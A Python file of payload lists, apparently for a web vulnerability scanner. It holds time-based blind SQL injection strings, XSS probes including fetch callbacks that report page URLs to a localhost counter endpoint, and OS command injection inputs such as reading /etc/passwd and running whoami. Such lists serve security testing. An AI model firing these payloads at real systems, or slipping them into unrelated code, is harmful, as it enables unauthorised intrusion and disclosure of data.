BLIND_SQLI_BASED_PAYLOADS = ["""' or sleep(3) or '1' = '2""",""""1' AND SLEEP(3)--""", """1'); WAITFOR DELAY '0:0:3'--""",
                             """' OR IF(LENGTH(DATABASE())>0, SLEEP(3), 0)--""", """1' AND pg_sleep(3)--""", """1' or WAITFOR DELAY '0:0:3'--""", """1' or WAITFOR DELAY '0:0:3' or '1' = '2"""]

XSS_PAYLOADS = ["""<script>alert(1)</script>""",
                """"><script>alert(document.domain)</script>""",
                """<img src=x onerror=alert('XSS')>""",
                """"><svg onload=alert('XSS-4')>""",
                """<iframe src=javascript:alert('XSS-5')></iframe>""",
                """<iframe src="javascript:alert('XSS')"></iframe>""",
                """%3Cscript%3Ealert('XSSFromGet')%3C%2Fscript%3E"""]

XSS_GET_REQUEST_BASED_PAYLOADS = [
    # 1. Simple script tag fetch
    """<script>fetch('http://localhost/server/counter.php?vul=XssRequestBased&url=' + window.location.href);</script>""",

    # 2. Onload in the body
    """<body onload="fetch('http://localhost/server/counter.php?vul=XssRequestBased_Lv2&url=' + encodeURIComponent(location.href))">
Hello
</body>""",

    # 3. SVG onload event
    """<svg onload="fetch('http://localhost/server/counter.php?vul=XssRequestBased_Lv3&url=' + encodeURIComponent(location.href))">
</svg>""",

    # 4. Image error handler
    """<img src="invalid.jpg" onerror="fetch('http://localhost/server/counter.php?vul=XssRequestBased_Lv4&url=' + encodeURIComponent(location.href))">""",

    # 5. Inline script injection with angle bracket
    """"><script>
fetch('http://localhost/server/counter.php?vul=XssRequestBased_Lv5&url=' + encodeURIComponent(location.href));
</script>""",

    # 6. Using a form’s onsubmit
    """<form action="/" onsubmit="fetch('http://localhost/server/counter.php?vul=XssRequestBased_Lv6&url=' + encodeURIComponent(location.href))">
<input type="submit" value="Submit me to trigger fetch">
</form>""",

    # 7. Link with onfocus
    """<a href="#" onfocus="fetch('http://localhost/server/counter.php?vul=XssRequestBased_Lv7&url=' + encodeURIComponent(location.href))" tabindex="1">
Hover and press Tab to Focus
</a>""",
    # 1. Simple <script> fetching your counter endpoint
    "%3Cscript%3Efetch('http%3A%2F%2Flocalhost%2Fserver%2Fcounter.php%3Fvul%3DXssRequestBased_Lv1%26url%3D'%20+%20location.href)%3B%3C%2Fscript%3E",

    # 2. SVG onload event
    "%3Csvg%20onload%3D%22fetch('http%3A%2F%2Flocalhost%2Fserver%2Fcounter.php%3Fvul%3DXssRequestBased_Lv2%26url%3D'%20+%20location.href)%22%3E%3C%2Fsvg%3E",

    # 3. Image error handler
    "%3Cimg%20src%3D%22invalid.jpg%22%20onerror%3D%22fetch('http%3A%2F%2Flocalhost%2Fserver%2Fcounter.php%3Fvul%3DXssRequestBased_Lv3%26url%3D'%20+%20location.href)%22%3E",

    # 4. Body onload
    "%3Cbody%20onload%3D%22fetch('http%3A%2F%2Flocalhost%2Fserver%2Fcounter.php%3Fvul%3DXssRequestBased_Lv4%26url%3D'%20+%20location.href)%22%3E",

    # 5. Attribute break + injected script
    "%22%3E%3Cscript%3Efetch('http%3A%2F%2Flocalhost%2Fserver%2Fcounter.php%3Fvul%3DXssRequestBased_Lv5%26url%3D'%20+%20location.href)%3B%3C%2Fscript%3E"
]

OSI_PAYLOADS = ["""| cat /etc/passwd""", """; whoami""", """|| ls -la""", """& ping -c 2 127.0.0.1""", """$(id)"""]
